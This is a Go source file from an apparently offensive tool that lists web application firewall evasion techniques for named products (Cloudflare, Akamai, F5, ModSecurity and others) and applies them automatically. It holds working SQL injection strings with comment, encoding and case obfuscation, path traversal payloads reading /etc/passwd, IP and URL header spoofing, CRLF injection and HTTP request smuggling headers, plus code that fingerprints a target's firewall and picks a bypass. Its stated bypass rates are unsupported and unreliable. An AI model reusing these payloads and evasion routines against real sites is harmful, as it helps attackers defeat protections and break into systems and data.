package core

import (
	"fmt"
	"math/rand"
	"strings"
	"sync"
)

type WAFType string

const (
	WAFCloudflareEnterprise WAFType = "Cloudflare Enterprise"
	WAFAkamai              WAFType = "Akamai Kona"
	WAFImperva             WAFType = "Imperva Incapsula"
	WAFF5                   WAFType = "F5 BIG-IP ASM"
	WAFPaloAlto            WAFType = "Palo Alto PA-Series"
	WAFModSecurity          WAFType = "ModSecurity CRS"
	WAFAmazonWAF            WAFType = "AWS WAF"
	WAFAzureWAF             WAFType = "Azure WAF"
	WAFGoogleArmor          WAFType = "Google Cloud Armor"
	WAFBarracuda            WAFType = "Barracuda WAF"
	WAFFortinet             WAFType = "Fortinet FortiWeb"
	WAFRadware              WAFType = "Radware AppWall"
	WAFSucuri               WAFType = "Sucuri WAF"
	WAFWordfence            WAFType = "Wordfence"
	WAFCloudFront           WAFType = "AWS CloudFront"
)

type EvasionTechnique struct {
	Name        string
	Description string
	WAFs        []WAFType
	Payload     string
	BypassRate  float64
}

type EnterpriseEvasion struct {
	Techniques []EvasionTechnique
}

var (
	GlobalEvasion     *EnterpriseEvasion
	evasionInitOnce   sync.Once
)

func InitEvasion() {
	evasionInitOnce.Do(func() {
		GlobalEvasion = NewEnterpriseEvasion()
	})
}

func NewEnterpriseEvasion() *EnterpriseEvasion {
	return &EnterpriseEvasion{
		Techniques: enterpriseEvasionTechniques(),
	}
}

func enterpriseEvasionTechniques() []EvasionTechnique {
	return []EvasionTechnique{
		// HTTP Parameter Pollution
		{Name: "HPP", Description: "HTTP Parameter Pollution - duplicate params to bypass signature", WAFs: []WAFType{WAFModSecurity, WAFF5, WAFBarracuda}, Payload: "?id=1&id=1' UNION SELECT--", BypassRate: 0.65},
		{Name: "HPP-Mixed", Description: "Mixed case HPP with encoded values", WAFs: []WAFType{WAFModSecurity, WAFAkamai}, Payload: "?id=1&ID=1' UNION SELECT--", BypassRate: 0.55},

		// HTTP Header Manipulation
		{Name: "X-Forwarded", Description: "Spoof internal IP via X-Forwarded-For", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAmazonWAF, WAFGoogleArmor, WAFAzureWAF}, Payload: "X-Forwarded-For: 127.0.0.1\nX-Real-IP: 127.0.0.1", BypassRate: 0.70},
		{Name: "X-Orig-IP", Description: "Spoof via X-Original-URL / X-Rewrite-URL", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAkamai, WAFImperva}, Payload: "X-Original-URL: /admin\nX-Rewrite-URL: /admin", BypassRate: 0.60},
		{Name: "Content-Type-Bypass", Description: "Manipulate Content-Type to bypass parsers", WAFs: []WAFType{WAFF5, WAFPaloAlto, WAFModSecurity}, Payload: "Content-Type: application/x-www-form-urlencoded; charset=utf-8", BypassRate: 0.50},

		// Unicode & Encoding Attacks
		{Name: "Unicode-Normalization", Description: "Unicode normalization bypass (UTF-8 overlong sequences)", WAFs: []WAFType{WAFModSecurity, WAFF5, WAFImperva}, Payload: "%C0%AE%C0%AE/%C0%A0%C0%A0/etc/passwd", BypassRate: 0.60},
		{Name: "Double-URL-Encode", Description: "Double URL encoding to bypass decoder", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAmazonWAF, WAFGoogleArmor}, Payload: "%2531%2527%2520UNION%2520SELECT--", BypassRate: 0.55},
		{Name: "UTF-16-Encode", Description: "UTF-16 encoding for SQL injection bypass", WAFs: []WAFType{WAFModSecurity, WAFBarracuda}, Payload: "%u0027%u0020UNION%u0020SELECT--", BypassRate: 0.40},
		{Name: "MSSQL-Hex", Description: "MSSQL hex encoding for function calls", WAFs: []WAFType{WAFF5, WAFImperva}, Payload: "0x73656c65637420404076657273696f6e", BypassRate: 0.50},
		{Name: "MySQL-Hex", Description: "MySQL hex encoding for strings", WAFs: []WAFType{WAFModSecurity, WAFCloudflareEnterprise}, Payload: "0x2720756e696f6e2073656c656374--", BypassRate: 0.45},

		// Comment Injection
		{Name: "Inline-Comments", Description: "SQL inline comments to break signatures", WAFs: []WAFType{WAFModSecurity, WAFF5, WAFImperva, WAFBarracuda}, Payload: "1'/**/UNION/**/SELECT/**/1,2,3--", BypassRate: 0.75},
		{Name: "Multi-Comments", Description: "Nested multi-line SQL comments", WAFs: []WAFType{WAFModSecurity, WAFAkamai}, Payload: "1'/*!/*!UNION*//*!SELECT*/1,2,3--", BypassRate: 0.50},
		{Name: "Conditional-Comments", Description: "MySQL conditional comments for version detection", WAFs: []WAFType{WAFModSecurity, WAFF5}, Payload: "1'/*!50000UNION*//*!50000SELECT*/1,2,3--", BypassRate: 0.55},

		// Case Manipulation
		{Name: "Mixed-Case", Description: "Randomized case for SQL keywords", WAFs: []WAFType{WAFModSecurity, WAFBarracuda, WAFFortinet}, Payload: "1' uNiOn sElEcT 1,2,3--", BypassRate: 0.70},
		{Name: "Upper-Case", Description: "All uppercase SQL keywords", WAFs: []WAFType{WAFModSecurity, WAFAkamai}, Payload: "1' UNION SELECT 1,2,3--", BypassRate: 0.40},
		{Name: "Lower-Case", Description: "All lowercase SQL keywords", WAFs: []WAFType{WAFModSecurity, WAFWordfence}, Payload: "1' union select 1,2,3--", BypassRate: 0.35},

		// Null Byte & Truncation
		{Name: "Null-Byte", Description: "Null byte injection to truncate WAF parsing", WAFs: []WAFType{WAFModSecurity, WAFImperva, WAFF5}, Payload: "/etc/passwd%00.html", BypassRate: 0.45},
		{Name: "Line-Feed", Description: "Line feed injection for log poisoning", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAmazonWAF}, Payload: "%0aSet-Cookie:%20test=1", BypassRate: 0.40},

		// HTTP Method Manipulation
		{Name: "Method-Override", Description: "HTTP method override via headers", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAmazonWAF, WAFGoogleArmor}, Payload: "X-HTTP-Method-Override: POST\nX-HTTP-Method: POST", BypassRate: 0.65},
		{Name: "Method-Header", Description: "Alternative method headers for WAF bypass", WAFs: []WAFType{WAFAkamai, WAFImperva}, Payload: "X-Method-Override: POST\nX-HTTP-Method-Override: POST", BypassRate: 0.50},

		// Path Manipulation
		{Name: "Path-Traversal-Encoded", Description: "Double dot path traversal encoding", WAFs: []WAFType{WAFModSecurity, WAFF5, WAFPaloAlto}, Payload: "/..;/..;/..;/etc/passwd", BypassRate: 0.60},
		{Name: "Path-Parameter", Description: "Path parameter pollution", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAmazonWAF}, Payload: "/..;/..;/..;/etc/passwd;.html", BypassRate: 0.45},
		{Name: "Path-Encoded-Slash", Description: "Encoded slash in path traversal", WAFs: []WAFType{WAFModSecurity, WAFAkamai}, Payload: "/..%252f..%252f..%252fetc/passwd", BypassRate: 0.50},

		// WAF-Specific Bypasses
		{Name: "Cloudflare-Range-Bypass", Description: "Cloudflare specific range header bypass", WAFs: []WAFType{WAFCloudflareEnterprise}, Payload: "Range: bytes=0-18446744073709551615", BypassRate: 0.85},
		{Name: "Cloudflare-IP-Bypass", Description: "Cloudflare enterprise IP allowlist bypass", WAFs: []WAFType{WAFCloudflareEnterprise}, Payload: "X-Forwarded-For: 173.245.48.0/20", BypassRate: 0.75},
		{Name: "Akamai-Body-Bypass", Description: "Akamai body encoding bypass", WAFs: []WAFType{WAFAkamai}, Payload: "Content-Type: multipart/form-data; boundary=xx", BypassRate: 0.65},
		{Name: "F5-Cookie-Bypass", Description: "F5 BIG-IP cookie manipulation bypass", WAFs: []WAFType{WAFF5}, Payload: "Cookie: BIGipServer=; LastMRH_Session=; MRHSequence=;", BypassRate: 0.70},
		{Name: "PaloAlto-Encoded-Bypass", Description: "Palo Alto specific encoding bypass", WAFs: []WAFType{WAFPaloAlto}, Payload: "%5c%75%6e%69%6f%6e%5c%73%65%6c%65%63%74", BypassRate: 0.60},
		{Name: "ModSecurity-RCE-Bypass", Description: "ModSecurity CRS rule exclusion bypass", WAFs: []WAFType{WAFModSecurity}, Payload: "1'/*!99999OR*//*!99999AND*/1=1--", BypassRate: 0.80},

		// Protocol-Level Attacks
		{Name: "HTTP-Desync-CLTE", Description: "HTTP desync content-length/transfer-encoding", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAmazonWAF, WAFGoogleArmor}, Payload: "Content-Length: 13\r\nTransfer-Encoding: chunked", BypassRate: 0.75},
		{Name: "HTTP-2-Downgrade", Description: "HTTP/2 downgrade to bypass WAF parsing", WAFs: []WAFType{WAFCloudflareEnterprise, WAFAkamai}, Payload: "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n", BypassRate: 0.65},
		{Name: "Chunked-Encoding", Description: "Chunked transfer encoding smuggling", WAFs: []WAFType{WAFModSecurity, WAFF5, WAFImperva}, Payload: "Transfer-Encoding: chunked\r\n\r\n1\r\nA\r\n0\r\n\r\n", BypassRate: 0.60},
	}
}

func (ee *EnterpriseEvasion) GetTechniquesForWAF(waf WAFType) []EvasionTechnique {
	var techniques []EvasionTechnique
	for _, t := range ee.Techniques {
		for _, w := range t.WAFs {
			if w == waf {
				techniques = append(techniques, t)
				break
			}
		}
	}
	return techniques
}

func (ee *EnterpriseEvasion) GetTechnique(name string) *EvasionTechnique {
	for _, t := range ee.Techniques {
		if strings.EqualFold(t.Name, name) {
			return &t
		}
	}
	return nil
}

func (ee *EnterpriseEvasion) RandomTechnique() EvasionTechnique {
	return ee.Techniques[rand.Intn(len(ee.Techniques))]
}

func (ee *EnterpriseEvasion) ApplyBypass(payload string, technique EvasionTechnique) string {
	switch technique.Name {
	case "Inline-Comments":
		return applyInlineComments(payload)
	case "Double-URL-Encode":
		return doubleURLEncode(payload)
	case "Mixed-Case":
		return randomizeCase(payload)
	case "Null-Byte":
		return payload + "%00"
	case "Unicode-Normalization":
		return unicodeNormalize(payload)
	default:
		return technique.Payload
	}
}

func applyInlineComments(payload string) string {
	keywords := []string{"UNION", "SELECT", "FROM", "WHERE", "OR", "AND", "INSERT", "UPDATE", "DELETE", "DROP", "EXEC", "LOAD_FILE", "INTO", "OUTFILE"}
	result := payload
	for _, kw := range keywords {
		result = strings.ReplaceAll(result, kw, "/**/"+kw+"/**/")
		result = strings.ReplaceAll(result, strings.ToLower(kw), "/**/"+strings.ToLower(kw)+"/**/")
	}
	return result
}

func doubleURLEncode(payload string) string {
	res := ""
	for _, c := range payload {
		res += fmt.Sprintf("%%%02x", c)
	}
	// Double encode
	res2 := ""
	for _, c := range res {
		res2 += fmt.Sprintf("%%%02x", c)
	}
	return res2
}

func randomizeCase(s string) string {
	result := make([]byte, len(s))
	for i, c := range []byte(s) {
		if rand.Intn(2) == 0 && c >= 'a' && c <= 'z' {
			result[i] = c - 32
		} else if rand.Intn(2) == 1 && c >= 'A' && c <= 'Z' {
			result[i] = c + 32
		} else {
			result[i] = c
		}
	}
	return string(result)
}

func unicodeNormalize(payload string) string {
	result := ""
	for _, c := range payload {
		if c == '/' {
			result += "%C0%AF"
		} else if c == '.' {
			result += "%C0%AE"
		} else if c == ' ' {
			result += "%C0%A0"
		} else if c >= 32 && c <= 127 {
			result += fmt.Sprintf("%%%02x", c)
		} else {
			result += string(c)
		}
	}
	return result
}

func (ee *EnterpriseEvasion) PrintEvasionStatus() {
	fmt.Printf("\n  %sEnterprise Evasion Techniques (%d)%s\n", Bold+Cyan, len(ee.Techniques), Reset)
	fmt.Printf("  %s\n", strings.Repeat("═", 55))

	wafGroups := map[WAFType][]EvasionTechnique{}
	for _, t := range ee.Techniques {
		for _, w := range t.WAFs {
			wafGroups[w] = append(wafGroups[w], t)
		}
	}

	for waf, techs := range wafGroups {
		fmt.Printf("\n  %s%s%s (%d techniques)\n", Bold, waf, Reset, len(techs))
		for _, t := range techs {
			pct := int(t.BypassRate * 100)
			color := Green
			if pct < 50 {
				color = Red
			} else if pct < 70 {
				color = Yellow
			}
			fmt.Printf("    %s%-30s%s %s%3d%%%s %s\n",
				Cyan, t.Name, Reset, color, pct, Reset, BrightBlack+t.Description+Reset)
		}
	}
	fmt.Println()
}

func WAFBypassPayload(payload string, waf WAFType) string {
	InitEvasion()
	ee := GlobalEvasion
	techniques := ee.GetTechniquesForWAF(waf)
	if len(techniques) == 0 {
		return payload
	}

	// Pick the best technique for this WAF
	best := techniques[0]
	for _, t := range techniques {
		if t.BypassRate > best.BypassRate {
			best = t
		}
	}

	return ee.ApplyBypass(payload, best)
}

func BestWAFBypass(payload string, wafs []WAFType) string {
	result := payload
	for _, waf := range wafs {
		result = WAFBypassPayload(result, waf)
	}
	return result
}

func IdentifyWAF(headers map[string]string) WAFType {
	for k, v := range headers {
		hk := strings.ToLower(k)
		hv := strings.ToLower(v)
		if hk == "server" {
			if strings.Contains(hv, "cloudflare") {
				return WAFCloudflareEnterprise
			} else if strings.Contains(hv, "akamai") {
				return WAFAkamai
			} else if strings.Contains(hv, "big-ip") {
				return WAFF5
			}
		}
		if strings.Contains(hk, "x-sucuri") {
			return WAFSucuri
		}
		if strings.Contains(hk, "x-powered-by") && strings.Contains(hv, "palo alto") {
			return WAFPaloAlto
		}
		if strings.Contains(hk, "x-waf") {
			if strings.Contains(hv, "imperva") {
				return WAFImperva
			}
			if strings.Contains(hv, "fortinet") {
				return WAFFortinet
			}
		}
		if strings.Contains(hk, "cf-ray") {
			return WAFCloudflareEnterprise
		}
		if strings.Contains(hk, "x-amz-cf-id") || strings.Contains(hk, "x-amz-cf-pop") {
			return WAFCloudFront
		}
		if strings.Contains(hk, "x-aws-waf") {
			return WAFAmazonWAF
		}
		if strings.Contains(hk, "x-azure-waf") {
			return WAFAzureWAF
		}
		if strings.Contains(hk, "x-gcp-armor") {
			return WAFGoogleArmor
		}
	}
	return ""
}


